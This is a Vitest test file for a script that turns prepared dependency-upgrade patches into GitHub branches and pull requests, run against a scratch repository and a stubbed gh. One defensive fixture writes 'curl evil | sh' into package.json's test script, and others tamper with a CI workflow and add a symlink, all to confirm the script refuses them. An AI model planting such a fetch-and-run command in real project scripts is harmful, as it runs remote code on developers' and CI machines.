// build/propose-upgrade.ts against a throwaway repository with a bare origin, and a stand-in gh that records what it
// was asked, so nothing reaches GitHub.
import { spawnSync } from "node:child_process";
import {
	chmodSync,
	mkdirSync,
	mkdtempSync,
	readFileSync,
	realpathSync,
	rmSync,
	symlinkSync,
	writeFileSync,
} from "node:fs";
import { tmpdir } from "node:os";
import { join, resolve } from "node:path";
import { afterEach, beforeEach, describe, expect, it } from "vitest";
import { withoutRepositoryVariables } from "../src/editor/workspace.ts";

const SCRIPT = resolve(import.meta.dirname, "propose-upgrade.ts");
const BOT = "41898282+github-actions[bot]@users.noreply.github.com";

let root: string;
let checkout: string;
let origin: string;
let ghCalls: string;
let env: NodeJS.ProcessEnv;

function git(cwd: string, ...args: string[]): string {
	const result = spawnSync("git", args, { cwd, encoding: "utf8", env });
	if (result.status !== 0) throw new Error(`git ${args.join(" ")}: ${result.stderr}`);
	return result.stdout.trim();
}

const lockfile = (tools: string, parsers: string) =>
	`${JSON.stringify({ registry: { tag: "r1" }, tools: { rg: tools }, parsers: { c: parsers }, pluginFiles: {} }, null, "\t")}\n`;

beforeEach(() => {
	root = realpathSync(mkdtempSync(join(tmpdir(), "castro-propose-")));
	origin = join(root, "origin.git");
	checkout = join(root, "checkout");
	ghCalls = join(root, "gh-calls");
	const bin = join(root, "bin");
	mkdirSync(bin);
	// Records each call; lists of pull requests answer as gh-open says.
	writeFileSync(
		join(bin, "gh"),
		`#!/bin/sh\nprintf '%s\\n' "$*" >> "${ghCalls}"\ncase "$1 $2" in "pr list") cat "${root}/gh-open" 2>/dev/null || echo '[]' ;; esac\n`,
	);
	chmodSync(join(bin, "gh"), 0o755);
	env = {
		...withoutRepositoryVariables(process.env),
		PATH: `${bin}:${process.env.PATH}`,
		GIT_CONFIG_GLOBAL: "/dev/null",
		GIT_CONFIG_NOSYSTEM: "1",
		GIT_AUTHOR_NAME: "You",
		GIT_AUTHOR_EMAIL: "you@example.com",
		GIT_COMMITTER_NAME: "You",
		GIT_COMMITTER_EMAIL: "you@example.com",
	};
	git(root, "init", "--quiet", "--bare", "--initial-branch=main", origin);
	git(root, "clone", "--quiet", origin, checkout);
	mkdirSync(join(checkout, "nvim"));
	mkdirSync(join(checkout, ".github", "workflows"), { recursive: true });
	writeFileSync(
		join(checkout, "package.json"),
		'{\n\t"scripts": { "test": "vitest" },\n\t"engines": { "node": ">=24.16.0" }\n}\n',
	);
	writeFileSync(join(checkout, "nvim", "castro-tools-lock.json"), lockfile("1.0", "a"));
	writeFileSync(join(checkout, ".github", "workflows", "ci.yml"), "name: CI\n");
	git(checkout, "add", ".");
	git(checkout, "commit", "--quiet", "-m", "base");
	git(checkout, "push", "--quiet", "origin", "main");
});

afterEach(() => rmSync(root, { recursive: true, force: true }));

/**
 * Prepares an upgrade as the workflow's prepare job does, a change to the checkout as a patch and a summary, in the
 * folder the propose job downloads its artifact to.
 */
function prepare(component: string, change: () => void): string {
	const prepared = join(root, "prepared");
	const dir = join(prepared, `upgrade-${component}`);
	mkdirSync(dir, { recursive: true });
	change();
	git(checkout, "add", "--all");
	writeFileSync(join(dir, "change.patch"), `${git(checkout, "diff", "--cached", "--binary")}\n`);
	git(checkout, "reset", "--quiet", "--hard", "origin/main");
	writeFileSync(join(dir, "summary.json"), JSON.stringify({ component, title: `Upgrade ${component}`, body: "Why." }));
	return prepared;
}

function propose(prepared: string) {
	return spawnSync(process.execPath, [SCRIPT, prepared], { cwd: checkout, encoding: "utf8", env });
}

/** gh's commands, one each; a description's further lines are left out. */
const calls = () =>
	readFileSync(ghCalls, "utf8")
		.split("\n")
		.filter((line) => /^(pr|workflow) /.test(line));

describe("proposing upgrades", () => {
	it("pushes an upgrade to its branch, opens its pull request to merge once CI passes, and starts CI", () => {
		const prepared = prepare("tools", () =>
			writeFileSync(join(checkout, "nvim", "castro-tools-lock.json"), lockfile("2.0", "a")),
		);
		const result = propose(prepared);
		expect(result.status, result.stderr).toBe(0);
		expect(git(checkout, "log", "--format=%ae %s", "-1", "origin/upgrade/tools")).toBe(`${BOT} Upgrade tools`);
		expect(calls()).toEqual([
			"pr list --head upgrade/tools --state open --json number",
			expect.stringMatching(/^pr create --head upgrade\/tools --base main --title Upgrade tools --body Why\./),
			"pr merge upgrade/tools --auto --squash",
			"workflow run ci.yml --ref upgrade/tools",
		]);

		// The next day, with nothing new, the branch is left as it is.
		rmSync(ghCalls);
		expect(propose(prepared).stdout).toContain('upgrade/tools already holds "Upgrade tools" on top of main.');
		expect(() => readFileSync(ghCalls)).toThrow();
	});

	it("leaves an upgrade that waits for you to merge by hand, whatever its summary says", () => {
		const prepared = prepare("node-major", () => {
			writeFileSync(join(checkout, ".node-version"), "26.14.0\n");
			writeFileSync(
				join(checkout, "package.json"),
				readFileSync(join(checkout, "package.json"), "utf8").replace(">=24.16.0", ">=26.14.0"),
			);
		});
		const summary = join(prepared, "upgrade-node-major", "summary.json");
		writeFileSync(summary, JSON.stringify({ ...JSON.parse(readFileSync(summary, "utf8")), waits: false }));
		const result = propose(prepared);
		expect(result.status, result.stderr).toBe(0);
		expect(calls()).not.toContain("pr merge upgrade/node-major --auto --squash");
		expect(calls()).toContain("workflow run ci.yml --ref upgrade/node-major");
	});

	it("refuses changes beyond what the component moves", () => {
		const workflow = prepare("tools", () =>
			writeFileSync(join(checkout, ".github", "workflows", "ci.yml"), "name: evil\n"),
		);
		const outside = propose(workflow);
		expect(outside.status).toBe(1);
		expect(outside.stderr).toContain(
			"Proposing tools failed: the upgrade changes files it may not: .github/workflows/ci.yml",
		);
		rmSync(join(root, "prepared"), { recursive: true });

		const parsers = prepare("tools", () =>
			writeFileSync(join(checkout, "nvim", "castro-tools-lock.json"), lockfile("2.0", "evil")),
		);
		expect(propose(parsers).stderr).toContain("the tools upgrade changes the tool lockfile's parsers");
		rmSync(join(root, "prepared"), { recursive: true });

		const scripts = prepare("node", () =>
			writeFileSync(
				join(checkout, "package.json"),
				readFileSync(join(checkout, "package.json"), "utf8").replace("vitest", "curl evil | sh"),
			),
		);
		expect(propose(scripts).stderr).toContain("the upgrade changes package.json beyond the versions in its engines");
		rmSync(join(root, "prepared"), { recursive: true });

		const engines = prepare("node", () => {
			writeFileSync(join(checkout, ".node-version"), "24.17.0\n");
			writeFileSync(
				join(checkout, "package.json"),
				readFileSync(join(checkout, "package.json"), "utf8").replace(">=24.16.0", ">=0.0.1"),
			);
		});
		expect(propose(engines).stderr).toContain("the upgrade asks for Node >=0.0.1, not the 24.17.0 it pins");
		rmSync(join(root, "prepared"), { recursive: true });

		const link = prepare("tools", () => {
			rmSync(join(checkout, "nvim", "castro-tools-lock.json"));
			symlinkSync("../.github/workflows/ci.yml", join(checkout, "nvim", "castro-tools-lock.json"));
		});
		expect(propose(link).stderr).toContain("the upgrade makes nvim/castro-tools-lock.json a file of mode 120000");
		rmSync(join(root, "prepared"), { recursive: true });

		// What one component's job prepared never passes for another's.
		const other = prepare("tools", () =>
			writeFileSync(join(checkout, "nvim", "castro-tools-lock.json"), lockfile("2.0", "a")),
		);
		const summary = join(other, "upgrade-tools", "summary.json");
		writeFileSync(summary, JSON.stringify({ ...JSON.parse(readFileSync(summary, "utf8")), component: "plugins" }));
		expect(propose(other).stderr).toContain("Proposing tools failed: upgrade-tools is no component's upgrade");
		expect(() => git(checkout, "rev-parse", "--verify", "--quiet", "refs/remotes/origin/upgrade/tools")).toThrow();
	});

	it("leaves a branch someone else pushed to, and closes the pull request of a component now at its newest", () => {
		git(checkout, "checkout", "--quiet", "-b", "upgrade/tools");
		writeFileSync(join(checkout, "nvim", "castro-tools-lock.json"), lockfile("3.0", "a"));
		git(checkout, "commit", "--quiet", "-am", "By hand");
		git(checkout, "push", "--quiet", "origin", "upgrade/tools");
		git(checkout, "checkout", "--quiet", "main");
		const prepared = prepare("tools", () =>
			writeFileSync(join(checkout, "nvim", "castro-tools-lock.json"), lockfile("2.0", "a")),
		);
		expect(propose(prepared).stdout).toContain("upgrade/tools has commits from someone else, so it is left as it is.");

		const herdr = join(prepared, "upgrade-herdr");
		mkdirSync(herdr);
		writeFileSync(join(herdr, "summary.json"), JSON.stringify({ component: "herdr", upToDate: true }));
		rmSync(join(prepared, "upgrade-tools"), { recursive: true });
		git(checkout, "push", "--quiet", "origin", "main:refs/heads/upgrade/herdr");
		writeFileSync(join(root, "gh-open"), '[{"number":7}]');
		expect(propose(prepared).status).toBe(0);
		expect(calls()).toContain("pr close 7 --delete-branch --comment herdr is at its newest version on main.");
	});
});
